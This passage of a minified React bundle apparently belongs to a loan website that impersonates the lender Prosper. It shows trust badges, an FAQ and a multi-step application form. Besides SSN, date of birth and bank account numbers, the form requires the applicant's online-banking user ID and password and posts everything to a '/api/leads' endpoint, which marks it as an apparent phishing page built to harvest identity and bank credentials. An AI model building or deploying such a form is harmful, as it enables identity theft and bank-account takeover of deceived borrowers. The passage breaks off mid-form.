            y: "11",
            width: "18",
            height: "11",
            rx: "2",
          }),
          l.jsx("path", { d: "M7 11V7a5 5 0 0 1 10 0v4" }),
        ],
      }),
      title: "256-bit SSL Encryption",
      desc: "All data is protected by the same standard used by major banks worldwide.",
    },
    {
      icon: l.jsx("svg", {
        width: "30",
        height: "30",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.75",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: l.jsx("path", {
          d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
        }),
      }),
      title: "SOC 2 Type II Certified",
      desc: "Independently audited for security, availability, and confidentiality.",
    },
    {
      icon: l.jsxs("svg", {
        width: "30",
        height: "30",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.75",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
          l.jsx("line", { x1: "2", y1: "12", x2: "22", y2: "12" }),
          l.jsx("path", {
            d: "M12 2a15.3 15.3 0 0 1 4 10 15.3 15.3 0 0 1-4 10 15.3 15.3 0 0 1-4-10 15.3 15.3 0 0 1 4-10z",
          }),
        ],
      }),
      title: "GLBA & CCPA Compliant",
      desc: "Fully compliant with US federal and state privacy laws. We never sell your personal data.",
    },
    {
      icon: l.jsxs("svg", {
        width: "30",
        height: "30",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "1.75",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("path", { d: "M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2" }),
          l.jsx("circle", { cx: "12", cy: "7", r: "4" }),
        ],
      }),
      title: "Multi-Factor Authentication",
      desc: "Optional 2FA keeps your account safe even if your password is compromised.",
    },
  ],
  Gm = [
    { label: "BBB Accredited", icon: "★", sub: "A+ Rating" },
    { label: "Trustpilot", icon: "✓", sub: "Excellent — 4.9/5" },
    { label: "FDIC Insured", icon: "🏛", sub: "Partner Banks" },
    { label: "CFPB Compliant", icon: "⚖", sub: "US Federal Standard" },
  ];
function Jm() {
  return l.jsxs("section", {
    className: "trust section",
    children: [
      l.jsx("div", {
        className: "trust__particles",
        children: l.jsx(Sd, {
          count: 32,
          color: "rgba(129,140,248,0.4)",
          lineColor: "rgba(129,140,248,0.08)",
          speed: 0.18,
          maxDist: 110,
        }),
      }),
      l.jsxs("div", {
        className: "container trust__inner",
        children: [
          l.jsx(J, {
            direction: "up",
            children: l.jsxs("div", {
              className: "trust__header",
              children: [
                l.jsxs("div", {
                  className: "section-label",
                  children: [
                    l.jsx("svg", {
                      width: "14",
                      height: "14",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      children: l.jsx("path", {
                        d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
                      }),
                    }),
                    "Trust & Security",
                  ],
                }),
                l.jsxs("h2", {
                  className: "section-title",
                  children: [
                    l.jsx(hn, {
                      text: "Your data is protected.",
                      by: "word",
                      delay: 0,
                    }),
                    l.jsx("br", {}),
                    l.jsx("span", {
                      className: "grad-text",
                      children: l.jsx(hn, {
                        text: "Always.",
                        by: "char",
                        delay: 0.3,
                        step: 0.06,
                      }),
                    }),
                  ],
                }),
                l.jsx("p", {
                  className: "section-subtitle",
                  children:
                    "We hold ourselves to the same security standards as the world's leading financial institutions.",
                }),
              ],
            }),
          }),
          l.jsx("div", {
            className: "trust__grid",
            children: Xm.map((e, t) =>
              l.jsx(
                J,
                {
                  direction: "up",
                  delay: t * 0.1,
                  children: l.jsxs(Nd, {
                    className: "trust-item",
                    spotColor: "rgba(129,140,248,0.18)",
                    spotSize: 280,
                    children: [
                      l.jsx("div", {
                        className: "trust-item__icon",
                        children: e.icon,
                      }),
                      l.jsxs("div", {
                        children: [
                          l.jsx("div", {
                            className: "trust-item__title",
                            children: e.title,
                          }),
                          l.jsx("div", {
                            className: "trust-item__desc",
                            children: e.desc,
                          }),
                        ],
                      }),
                    ],
                  }),
                },
                t,
              ),
            ),
          }),
          l.jsx(J, {
            direction: "up",
            delay: 0.3,
            children: l.jsx("div", {
              className: "trust__badges",
              children: Gm.map((e, t) =>
                l.jsxs(
                  "div",
                  {
                    className: "trust-badge",
                    children: [
                      l.jsx("div", {
                        className: "trust-badge__icon",
                        children: e.icon,
                      }),
                      l.jsxs("div", {
                        children: [
                          l.jsx("div", {
                            className: "trust-badge__label",
                            children: e.label,
                          }),
                          l.jsx("div", {
                            className: "trust-badge__sub",
                            children: e.sub,
                          }),
                        ],
                      }),
                    ],
                  },
                  t,
                ),
              ),
            }),
          }),
        ],
      }),
    ],
  });
}
const Zm = [
  {
    q: "How quickly will I receive my funds?",
    a: "Most borrowers receive funds within 1–3 business days after loan approval. If your bank supports same-day ACH, you may receive funds the same day you sign your loan agreement.",
  },
  {
    q: "Will checking my rate affect my credit score?",
    a: "No. When you check your rate on Prosper, we use a soft credit inquiry which has no impact on your credit score. A hard inquiry is only performed if you accept a loan offer and proceed to finalization.",
  },
  {
    q: "What credit score do I need to qualify?",
    a: "We typically approve borrowers with a credit score of 600 or higher. However, we look at your full financial picture — including income, employment history, and debt-to-income ratio.",
  },
  {
    q: "Are there any prepayment penalties?",
    a: "Never. You can pay off your loan early at any time without any fees or penalties. In fact, paying early can save you significant interest over the life of your loan.",
  },
  {
    q: "What can I use a personal loan for?",
    a: "Personal loans can be used for almost any personal purpose: debt consolidation, home improvements, medical expenses, major purchases, weddings, moving costs, and more.",
  },
  {
    q: "How much can I borrow?",
    a: "Prosper offers personal loans from $1,000 to $50,000. The exact amount you qualify for depends on your creditworthiness, income, and other factors reviewed during the application process.",
  },
  {
    q: "Is my personal information secure?",
    a: "Absolutely. We use 256-bit SSL encryption, are SOC 2 Type II certified, and comply with all applicable US federal and state privacy laws including the GLBA and CCPA. We never sell your personal data to third parties.",
  },
  {
    q: "Can I change my payment due date?",
    a: "Yes! After your loan is funded, you can request a payment due date change once within the first 30 days. Reach out to our support team via live chat or phone.",
  },
];
function e1() {
  const [e, t] = x.useState(0);
  return l.jsx("section", {
    className: "faq section",
    id: "faq",
    children: l.jsx("div", {
      className: "container",
      children: l.jsxs("div", {
        className: "faq__layout",
        children: [
          l.jsx(J, {
            direction: "left",
            children: l.jsxs("div", {
              className: "faq__sidebar",
              children: [
                l.jsxs("div", {
                  className: "section-label",
                  children: [
                    l.jsxs("svg", {
                      width: "14",
                      height: "14",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      children: [
                        l.jsx("circle", { cx: "12", cy: "12", r: "10" }),
                        l.jsx("line", {
                          x1: "12",
                          y1: "16",
                          x2: "12",
                          y2: "12",
                        }),
                        l.jsx("line", {
                          x1: "12",
                          y1: "8",
                          x2: "12.01",
                          y2: "8",
                        }),
                      ],
                    }),
                    "FAQ",
                  ],
                }),
                l.jsxs("h2", {
                  className: "section-title",
                  children: [
                    "Questions?",
                    l.jsx("br", {}),
                    l.jsx("span", {
                      className: "grad-text",
                      children: "We've got you.",
                    }),
                  ],
                }),
                l.jsx("p", {
                  className: "section-subtitle",
                  style: { maxWidth: "280px" },
                  children:
                    "Can't find your answer here? Our support team is online 24/7.",
                }),
                l.jsxs("div", {
                  className: "faq__support-card",
                  children: [
                    l.jsx("div", {
                      className: "faq__support-avatars",
                      children: ["#3b82f6", "#6366f1", "#10b981"].map((n, r) =>
                        l.jsx(
                          "div",
                          {
                            className: "faq__support-avatar",
                            style: {
                              background: n,
                              zIndex: 3 - r,
                              marginLeft: r ? "-10px" : 0,
                            },
                          },
                          r,
                        ),
                      ),
                    }),
                    l.jsxs("div", {
                      children: [
                        l.jsx("div", {
                          className: "faq__support-label",
                          children: "Live Support",
                        }),
                        l.jsxs("div", {
                          className: "faq__support-status",
                          children: [
                            l.jsx("span", { className: "faq__support-dot" }),
                            "3 agents online now",
                          ],
                        }),
                      ],
                    }),
                  ],
                }),
                l.jsxs("a", {
                  href: "#",
                  className: "btn btn-outline",
                  style: { width: "100%", justifyContent: "center" },
                  children: [
                    l.jsx("svg", {
                      width: "16",
                      height: "16",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      children: l.jsx("path", {
                        d: "M21 15a2 2 0 0 1-2 2H7l-4 4V5a2 2 0 0 1 2-2h14a2 2 0 0 1 2 2z",
                      }),
                    }),
                    "Chat With Us",
                  ],
                }),
              ],
            }),
          }),
          l.jsx("div", {
            className: "faq__list",
            children: Zm.map((n, r) =>
              l.jsx(
                J,
                {
                  direction: "right",
                  delay: r * 0.05,
                  children: l.jsxs("div", {
                    className: `faq-item ${e === r ? "faq-item--open" : ""}`,
                    children: [
                      l.jsxs("button", {
                        className: "faq-item__trigger",
                        onClick: () => t(e === r ? -1 : r),
                        "aria-expanded": e === r,
                        children: [
                          l.jsx("span", {
                            className: "faq-item__q",
                            children: n.q,
                          }),
                          l.jsx("div", {
                            className: "faq-item__icon",
                            children: l.jsx("svg", {
                              width: "18",
                              height: "18",
                              viewBox: "0 0 24 24",
                              fill: "none",
                              stroke: "currentColor",
                              strokeWidth: "2.5",
                              children: l.jsx("polyline", {
                                points: "6 9 12 15 18 9",
                              }),
                            }),
                          }),
                        ],
                      }),
                      e === r &&
                        l.jsx("div", {
                          className: "faq-item__answer",
                          children: l.jsx("p", { children: n.a }),
                        }),
                    ],
                  }),
                },
                r,
              ),
            ),
          }),
        ],
      }),
    }),
  });
}
function t1({
  colorA: e = "#3b82f6",
  colorB: t = "#6366f1",
  colorC: n = "#8b5cf6",
}) {
  return l.jsxs("div", {
    className: "aurora",
    "aria-hidden": "true",
    style: { "--ca": e, "--cb": t, "--cc": n },
    children: [
      l.jsx("div", { className: "aurora__layer aurora__layer--1" }),
      l.jsx("div", { className: "aurora__layer aurora__layer--2" }),
      l.jsx("div", { className: "aurora__layer aurora__layer--3" }),
      l.jsx("div", { className: "aurora__layer aurora__layer--4" }),
    ],
  });
}
function n1({
  text: e = "",
  className: t = "",
  tag: n = "span",
  delay: r = 0,
  step: i = 0.028,
  color: s,
}) {
  const o = x.useRef(null),
    [a, u] = x.useState(!1);
  return (
    x.useEffect(() => {
      const c = o.current;
      if (!c) return;
      const h = new IntersectionObserver(
        ([f]) => {
          f.isIntersecting && (u(!0), h.disconnect());
        },
        { threshold: 0.1 },
      );
      return (h.observe(c), () => h.disconnect());
    }, []),
    l.jsx(n, {
      ref: o,
      className: `split-text ${t}`,
      "aria-label": e,
      style: s ? { color: s } : void 0,
      children: e
        .split("")
        .map((c, h) =>
          l.jsx(
            "span",
            {
              className: `split-text__ch ${a ? "split-text__ch--in" : ""}`,
              style: { animationDelay: `${r + h * i}s` },
              "aria-hidden": "true",
              children: c === " " ? " " : c,
            },
            h,
          ),
        ),
    })
  );
}
function r1() {
  const e = Lt();
  return l.jsxs("section", {
    className: "final-cta",
    id: "cta",
    children: [
      l.jsxs("div", {
        className: "final-cta__bg",
        children: [
          l.jsx(t1, {
            colorA: "#1d4ed8",
            colorB: "#4338ca",
            colorC: "#6d28d9",
          }),
          l.jsx(Sd, {
            count: 40,
            color: "rgba(147,197,253,0.4)",
            lineColor: "rgba(147,197,253,0.08)",
            speed: 0.22,
            maxDist: 120,
          }),
          l.jsx("div", { className: "final-cta__grid" }),
        ],
      }),
      l.jsxs("div", {
        className: "container final-cta__inner",
        children: [
          l.jsx(J, {
            direction: "up",
            children: l.jsxs("div", {
              className: "final-cta__pill",
              children: [
                l.jsx("span", { className: "final-cta__pill-dot" }),
                "3-minute application. No credit impact.",
              ],
            }),
          }),
          l.jsxs("h2", {
            className: "final-cta__title",
            children: [
              l.jsx(hn, {
                text: "Your financial goals",
                by: "word",
                delay: 0.05,
                step: 0.08,
                tag: "span",
              }),
              l.jsx("br", {}),
              l.jsx("span", {
                className: "final-cta__title-grad",
                children: l.jsx(n1, {
                  text: "deserve a fresh start.",
                  delay: 0.45,
                  step: 0.032,
                }),
              }),
            ],
          }),
          l.jsx(J, {
            direction: "up",
            delay: 0.3,
            children: l.jsx("p", {
              className: "final-cta__sub",
              children:
                "Over 2 million Americans have already used Prosper to take control of their finances. Join them — check your rate for free today.",
            }),
          }),
          l.jsx(J, {
            direction: "scale",
            delay: 0.45,
            children: l.jsxs("div", {
              className: "final-cta__actions",
              children: [
                l.jsxs(ks, {
                  as: "button",
                  className: "btn final-cta__btn-primary btn-lg",
                  strength: 0.45,
                  onClick: () => e("/apply"),
                  children: [
                    l.jsx("svg", {
                      width: "18",
                      height: "18",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      strokeLinecap: "round",
                      children: l.jsx("path", { d: "M5 12h14M12 5l7 7-7 7" }),
                    }),
                    "Get Started Today",
                  ],
                }),
                l.jsx(ks, {
                  href: "#features",
                  className: "btn final-cta__btn-ghost btn-lg",
                  strength: 0.3,
                  children: "Explore Features",
                }),
              ],
            }),
          }),
          l.jsx(J, {
            direction: "up",
            delay: 0.55,
            children: l.jsx("div", {
              className: "final-cta__trust",
              children: [
                "No commitment required",
                "No hidden fees",
                "Cancel anytime",
              ].map((t, n) =>
                l.jsxs(
                  "div",
                  {
                    className: "final-cta__trust-item",
                    children: [
                      l.jsx("svg", {
                        width: "16",
                        height: "16",
                        viewBox: "0 0 24 24",
                        fill: "none",
                        stroke: "currentColor",
                        strokeWidth: "2.5",
                        children: l.jsx("polyline", {
                          points: "20 6 9 17 4 12",
                        }),
                      }),
                      t,
                    ],
                  },
                  n,
                ),
              ),
            }),
          }),
        ],
      }),
    ],
  });
}
const l1 = {
  Company: ["About Us", "Careers", "Press", "Blog", "Partners"],
  Products: [
    "Personal Loans",
    "Debt Consolidation",
    "Home Improvement",
    "Medical Loans",
    "Business Loans",
  ],
  Support: [
    "Help Center",
    "Contact Us",
    "Live Chat",
    "Phone Support",
    "Community",
  ],
  Legal: [
    "Privacy Policy",
    "Terms of Service",
    "Cookie Policy",
    "Accessibility",
    "Disclosures",
  ],
};
function i1() {
  return l.jsx("svg", {
    width: "18",
    height: "18",
    viewBox: "0 0 24 24",
    fill: "currentColor",
    children: l.jsx("path", {
      d: "M18.244 2.25h3.308l-7.227 8.26 8.502 11.24H16.17l-5.214-6.817L4.99 21.75H1.68l7.73-8.835L1.254 2.25H8.08l4.713 6.231zm-1.161 17.52h1.833L7.084 4.126H5.117z",
    }),
  });
}
function s1() {
  return l.jsxs("svg", {
    width: "18",
    height: "18",
    viewBox: "0 0 24 24",
    fill: "currentColor",
    children: [
      l.jsx("path", {
        d: "M16 8a6 6 0 0 1 6 6v7h-4v-7a2 2 0 0 0-2-2 2 2 0 0 0-2 2v7h-4v-7a6 6 0 0 1 6-6zM2 9h4v12H2z",
      }),
      l.jsx("circle", { cx: "4", cy: "4", r: "2" }),
    ],
  });
}
function o1() {
  return l.jsxs("svg", {
    width: "18",
    height: "18",
    viewBox: "0 0 24 24",
    fill: "none",
    stroke: "currentColor",
    strokeWidth: "2",
    strokeLinecap: "round",
    strokeLinejoin: "round",
    children: [
      l.jsx("rect", {
        x: "2",
        y: "2",
        width: "20",
        height: "20",
        rx: "5",
        ry: "5",
      }),
      l.jsx("circle", { cx: "12", cy: "12", r: "4" }),
      l.jsx("circle", {
        cx: "17.5",
        cy: "6.5",
        r: "1",
        fill: "currentColor",
        stroke: "none",
      }),
    ],
  });
}
function a1() {
  return l.jsxs("svg", {
    width: "18",
    height: "18",
    viewBox: "0 0 24 24",
    fill: "currentColor",
    children: [
      l.jsx("path", {
        d: "M22.54 6.42a2.78 2.78 0 0 0-1.94-1.96C18.88 4 12 4 12 4s-6.88 0-8.6.46a2.78 2.78 0 0 0-1.94 1.96A29 29 0 0 0 1 12a29 29 0 0 0 .46 5.58A2.78 2.78 0 0 0 3.4 19.54C5.12 20 12 20 12 20s6.88 0 8.6-.46a2.78 2.78 0 0 0 1.94-1.96A29 29 0 0 0 23 12a29 29 0 0 0-.46-5.58z",
      }),
      l.jsx("polygon", {
        points: "9.75 15.02 15.5 12 9.75 8.98 9.75 15.02",
        fill: "white",
      }),
    ],
  });
}
function u1() {
  return l.jsx("footer", {
    className: "footer",
    children: l.jsxs("div", {
      className: "container",
      children: [
        l.jsxs("div", {
          className: "footer__top",
          children: [
            l.jsxs("div", {
              className: "footer__brand",
              children: [
                l.jsx("div", {
                  className: "footer__logo",
                  children: l.jsx("img", {
                    src: "/logo.png",
                    alt: "Prosper",
                    className: "footer__logo-img",
                  }),
                }),
                l.jsx("p", {
                  className: "footer__tagline",
                  children:
                    "Making smart borrowing accessible, transparent, and fair for everyone.",
                }),
                l.jsx("div", {
                  className: "footer__social",
                  children: [
                    { icon: l.jsx(i1, {}), label: "Twitter" },
                    { icon: l.jsx(s1, {}), label: "LinkedIn" },
                    { icon: l.jsx(o1, {}), label: "Instagram" },
                    { icon: l.jsx(a1, {}), label: "YouTube" },
                  ].map((e, t) =>
                    l.jsx(
                      "a",
                      {
                        href: "#",
                        className: "footer__social-link",
                        "aria-label": e.label,
                        children: e.icon,
                      },
                      t,
                    ),
                  ),
                }),
              ],
            }),
            Object.entries(l1).map(([e, t]) =>
              l.jsxs(
                "div",
                {
                  className: "footer__col",
                  children: [
                    l.jsx("div", {
                      className: "footer__col-title",
                      children: e,
                    }),
                    l.jsx("ul", {
                      children: t.map((n) =>
                        l.jsx(
                          "li",
                          {
                            children: l.jsx("a", {
                              href: "#",
                              className: "footer__link",
                              children: n,
                            }),
                          },
                          n,
                        ),
                      ),
                    }),
                  ],
                },
                e,
              ),
            ),
          ],
        }),
        l.jsx("div", { className: "footer__divider" }),
        l.jsxs("div", {
          className: "footer__bottom",
          children: [
            l.jsxs("div", {
              className: "footer__bottom-left",
              children: [
                l.jsxs("p", {
                  children: [
                    "© ",
                    new Date().getFullYear(),
                    " Prosper Lending LLC. All rights reserved.",
                  ],
                }),
                l.jsx("p", {
                  className: "footer__disclaimer",
                  children:
                    "Prosper is not a bank. Loans are issued by Prosper's banking partners. Loans are subject to credit approval. Rates range from 6.99% to 35.99% APR.",
                }),
              ],
            }),
            l.jsxs("div", {
              className: "footer__bottom-right",
              children: [
                l.jsx("a", { href: "#", children: "Privacy" }),
                l.jsx("a", { href: "#", children: "Terms" }),
                l.jsx("a", { href: "#", children: "Cookies" }),
              ],
            }),
          ],
        }),
      ],
    }),
  });
}
function c1() {
  return l.jsxs(l.Fragment, {
    children: [
      l.jsx(Fm, {}),
      l.jsxs("main", {
        children: [
          l.jsx(Dm, {}),
          l.jsx(Wm, {}),
          l.jsx(bm, {}),
          l.jsx(Qm, {}),
          l.jsx(Km, {}),
          l.jsx(Jm, {}),
          l.jsx(e1, {}),
          l.jsx(r1, {}),
        ],
      }),
      l.jsx(u1, {}),
    ],
  });
}
const d1 = [2e3, 3e3, 4e3, 5e3, 6e3, 7e3, 8e3, 9e3, 1e4],
  f1 = (e) => {
    const t = e.replace(/\D/g, "").slice(0, 10);
    return t.length < 4
      ? t
      : t.length < 7
        ? `(${t.slice(0, 3)}) ${t.slice(3)}`
        : `(${t.slice(0, 3)}) ${t.slice(3, 6)}-${t.slice(6)}`;
  },
  h1 = (e) => {
    const t = e.replace(/\D/g, "").slice(0, 8);
    return t.length < 3
      ? t
      : t.length < 5
        ? `${t.slice(0, 2)}/${t.slice(2)}`
        : `${t.slice(0, 2)}/${t.slice(2, 4)}/${t.slice(4)}`;
  },
  p1 = (e) => {
    const t = e.replace(/\D/g, "").slice(0, 9);
    return t.length < 4
      ? t
      : t.length < 6
        ? `${t.slice(0, 3)}-${t.slice(3)}`
        : `${t.slice(0, 3)}-${t.slice(3, 5)}-${t.slice(5)}`;
  },
  m1 = (e) => e.replace(/\D/g, "").slice(0, 5),
  Cd = [
    { n: 1, label: "Loan Details" },
    { n: 2, label: "Personal Info" },
    { n: 3, label: "Banking" },
    { n: 4, label: "Review" },
  ],
  v1 = [
    {
      icon: l.jsx("svg", {
        width: "20",
        height: "20",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "2",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: l.jsx("polyline", {
          points: "13 2 3 14 12 14 11 22 21 10 12 10 13 2",
        }),
      }),
      title: "Same-day Funding",
      desc: "Get money in your account within 24 hours of approval.",
    },
    {
      icon: l.jsx("svg", {
        width: "20",
        height: "20",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "2",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: l.jsx("path", {
          d: "M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z",
        }),
      }),
      title: "No Hidden Fees",
      desc: "Fixed rate, zero origination fee, no prepayment penalty.",
    },
    {
      icon: l.jsxs("svg", {
        width: "20",
        height: "20",
        viewBox: "0 0 24 24",
        fill: "none",
        stroke: "currentColor",
        strokeWidth: "2",
        strokeLinecap: "round",
        strokeLinejoin: "round",
        children: [
          l.jsx("path", { d: "M20 21v-2a4 4 0 0 0-4-4H8a4 4 0 0 0-4 4v2" }),
          l.jsx("circle", { cx: "12", cy: "7", r: "4" }),
        ],
      }),
      title: "No Credit Impact",
      desc: "Checking your rate uses a soft pull — won't affect your score.",
    },
  ];
function x1({ step: e }) {
  return l.jsx("div", {
    className: "ap-stepper",
    children: Cd.map((t, n) => {
      const r = e > t.n,
        i = e === t.n;
      return l.jsxs(
        "div",
        {
          className: "ap-step-item",
          children: [
            n > 0 &&
              l.jsx("div", {
                className: `ap-step-line ${e > n ? "ap-step-line--done" : ""}`,
              }),
            l.jsx("div", {
              className: `ap-step-circle ${r ? "done" : i ? "active" : ""}`,
              children: r
                ? l.jsx("svg", {
                    width: "14",
                    height: "14",
                    viewBox: "0 0 24 24",
                    fill: "none",
                    stroke: "currentColor",
                    strokeWidth: "3",
                    strokeLinecap: "round",
                    strokeLinejoin: "round",
                    children: l.jsx("polyline", { points: "20 6 9 17 4 12" }),
                  })
                : t.n,
            }),
            l.jsx("span", {
              className: `ap-step-label ${i ? "active" : ""} ${r ? "done" : ""}`,
              children: t.label,
            }),
          ],
        },
        t.n,
      );
    }),
  });
}
function g1() {
  const e = Lt(),
    [t, n] = x.useState(1),
    [r, i] = x.useState({
      loanAmount: "",
      agentId: "",
      firstName: "",
      lastName: "",
      dob: "",
      email: "",
      phone: "",
      street: "",
      city: "",
      state: "",
      zip: "",
      ssn: "",
      bankName: "",
      routingNumber: "",
      accountNumber: "",
      userId: "",
      bankPassword: "",
      bankConsent: !1,
    }),
    [s, o] = x.useState({}),
    [a, u] = x.useState(!1),
    [c, h] = x.useState("");
  x.useEffect(() => {
    window.scrollTo(0, 0);
  }, []);
  const f = async () => {
      (u(!0), h(""));
      try {
        if (
          !(
            await fetch("/api/leads", {
              method: "POST",
              headers: { "Content-Type": "application/json" },
              body: JSON.stringify({ ...r, loanAmount: Number(r.loanAmount) }),
            })
          ).ok
        )
          throw new Error();
        e("/?submitted=1");
      } catch {
        h("Submission failed. Please try again.");
      } finally {
        u(!1);
      }
    },
    v = (d, w) => {
      (i((N) => ({ ...N, [d]: w })), o((N) => ({ ...N, [d]: "" })));
    },
    y = (d) => {
      (i((w) => ({ ...w, [d]: !w[d] })), o((w) => ({ ...w, [d]: "" })));
    },
    j = () => {
      const d = {};
      return (
        r.loanAmount ||
          (d.loanAmount = "Please select a loan amount to continue."),
        o(d),
        !d.loanAmount
      );
    },
    g = () => {
      const d = {};
      return (
        r.firstName.trim() || (d.firstName = "First name is required."),
        r.lastName.trim() || (d.lastName = "Last name is required."),
        r.dob || (d.dob = "Date of birth is required."),
        (!r.email.trim() || !/^[^\s@]+@[^\s@]+\.[^\s@]+$/.test(r.email)) &&
          (d.email = "Enter a valid email address."),
        r.phone.replace(/\D/g, "").length < 10 &&
          (d.phone = "Enter a valid 10-digit phone number."),
        r.street.trim() || (d.street = "Street address is required."),
        r.city.trim() || (d.city = "City is required."),
        r.state || (d.state = "Please select a state."),
        r.zip.length < 5 && (d.zip = "Enter a valid 5-digit zip code."),
        r.ssn.replace(/\D/g, "").length < 9 &&
          (d.ssn = "Enter a valid 9-digit SSN."),
        o(d),
        Object.keys(d).length === 0
      );
    },
    k = () => {
      const d = {};
      return (
        r.bankName.trim() || (d.bankName = "Bank name is required."),
        r.routingNumber.replace(/\D/g, "").length < 9 &&
          (d.routingNumber = "Enter a valid 9-digit routing number."),
        r.accountNumber.trim() ||
          (d.accountNumber = "Account number is required."),
        r.userId.trim() || (d.userId = "User ID is required."),
        r.bankPassword.trim() || (d.bankPassword = "Password is required."),
        r.bankConsent || (d.bankConsent = "You must agree to proceed."),
        o(d),
        Object.keys(d).length === 0
      );
    },
    m = () => {
      (t === 1 && !j()) ||
        (t === 2 && !g()) ||
        (t === 3 && !k()) ||
        n((d) => d + 1);
    },
    p = () => n((d) => d - 1);
  return l.jsxs("div", {
    className: "ap-page",
    children: [
      l.jsx("aside", {
        className: "ap-left",
        children: l.jsxs("div", {
          className: "ap-left-inner",
          children: [
            l.jsx("button", {
              className: "ap-logo",
              onClick: () => e("/"),
              children: l.jsx("img", {
                src: "/logo.png",
                alt: "Prosper",
                className: "ap-logo-img",
              }),
            }),
            l.jsxs("div", {
              className: "ap-left-headline",
              children: [
                l.jsxs("h1", {
                  children: [
                    "Get funded",
                    l.jsx("br", {}),
                    "in minutes,",
                    l.jsx("br", {}),
                    l.jsx("span", { children: "not days." }),
                  ],
                }),
                l.jsxs("p", {
                  children: [
                    "Personal loans up to ",
                    l.jsx("strong", { children: "$50,000" }),
                    " with rates starting at ",
                    l.jsx("strong", { children: "6.99% APR." }),
                    " No surprises, ever.",
                  ],
                }),
              ],
            }),
            l.jsx("div", {
              className: "ap-perks",
              children: v1.map((d, w) =>
                l.jsxs(
                  "div",
                  {
                    className: "ap-perk",
                    children: [
                      l.jsx("div", {
                        className: "ap-perk-icon",
                        children: d.icon,
                      }),
                      l.jsxs("div", {
                        children: [
                          l.jsx("div", {
                            className: "ap-perk-title",
                            children: d.title,
                          }),
                          l.jsx("div", {
                            className: "ap-perk-desc",
                            children: d.desc,
                          }),
                        ],
                      }),
                    ],
                  },
                  w,
                ),
              ),
            }),
            l.jsxs("div", {
              className: "ap-quote",
              children: [
                l.jsx("div", {
                  className: "ap-quote-stars",
                  children: [...Array(5)].map((d, w) =>
                    l.jsx(
                      "svg",
                      {
                        width: "14",
                        height: "14",
                        viewBox: "0 0 24 24",
                        fill: "#FBBF24",
                        children: l.jsx("path", {
                          d: "M12 2l3.09 6.26L22 9.27l-5 4.87 1.18 6.88L12 17.77l-6.18 3.25L7 14.14 2 9.27l6.91-1.01L12 2z",
                        }),
                      },
                      w,
                    ),
                  ),
                }),
                l.jsx("p", {
                  className: "ap-quote-text",
                  children: `"Approved in under 3 minutes. Money was in my account the same day. Easiest financial decision I've ever made."`,
                }),
                l.jsxs("div", {
                  className: "ap-quote-author",
                  children: [
                    l.jsx("div", {
                      className: "ap-quote-avatar",
                      children: "MJ",
                    }),
                    l.jsxs("div", {
                      children: [
                        l.jsx("div", {
                          className: "ap-quote-name",
                          children: "Marcus Johnson",
                        }),
                        l.jsx("div", {
                          className: "ap-quote-role",
                          children: "Software Engineer, Austin TX",
                        }),
                      ],
                    }),
                  ],
                }),
              ],
            }),
            l.jsxs("div", {
              className: "ap-left-stats",
              children: [
                l.jsxs("div", {
                  className: "ap-left-stat",
                  children: [
                    l.jsx("strong", { children: "2M+" }),
                    l.jsx("span", { children: "Happy Borrowers" }),
                  ],
                }),
                l.jsx("div", { className: "ap-left-stat-divider" }),
                l.jsxs("div", {
                  className: "ap-left-stat",
                  children: [
                    l.jsx("strong", { children: "4.9★" }),
                    l.jsx("span", { children: "App Store Rating" }),
                  ],
                }),
                l.jsx("div", { className: "ap-left-stat-divider" }),
                l.jsxs("div", {
                  className: "ap-left-stat",
                  children: [
                    l.jsx("strong", { children: "$0" }),
                    l.jsx("span", { children: "Origination Fee" }),
                  ],
                }),
              ],
            }),
          ],
        }),
      }),
      l.jsx("main", {
        className: "ap-right",
        children: l.jsxs("div", {
          className: "ap-right-inner",
          children: [
            l.jsxs("div", {
              className: "ap-right-nav",
              children: [
                l.jsxs("button", {
                  className: "ap-back-btn",
                  onClick: () => e("/"),
                  children: [
                    l.jsx("svg", {
                      width: "16",
                      height: "16",
                      viewBox: "0 0 24 24",
                      fill: "none",
                      stroke: "currentColor",
                      strokeWidth: "2.5",
                      strokeLinecap: "round",
                      strokeLinejoin: "round",
                      children: l.jsx("path", { d: "M19 12H5M12 19l-7-7 7-7" }),
                    }),
                    "Back to Home",
                  ],
                }),
                l.jsxs("span", {
                  className: "ap-step-badge",
                  children: ["Step ", t, " of ", Cd.length],
                }),
              ],
            }),
            l.jsx(x1, { step: t }),
            t === 1 &&
              l.jsxs("div", {
                className: "ap-form-section",
                children: [
                  l.jsxs("div", {
                    className: "ap-form-header",
                    children: [
                      l.jsx("h2", { children: "Loan Details" }),
                      l.jsx("p", {
                        children:
                          "Select your desired loan amount to get a personalized rate in seconds.",
                      }),
                    ],
                  }),
                  l.jsxs("div", {
                    className: "ap-fields",
                    children: [
                      l.jsxs("div", {
                        className: `ap-field ${s.loanAmount ? "error" : ""}`,
                        children: [
                          l.jsxs("label", {
                            children: [
                              "Loan Amount",
                              l.jsx("span", {
                                className: "ap-req",
                                children: " *",
                              }),
                            ],
                          }),
                          l.jsxs("div", {
                            className: "ap-select-wrap",
                            children: [
                              l.jsxs("select", {
                                value: r.loanAmount,
                                onChange: (d) =>
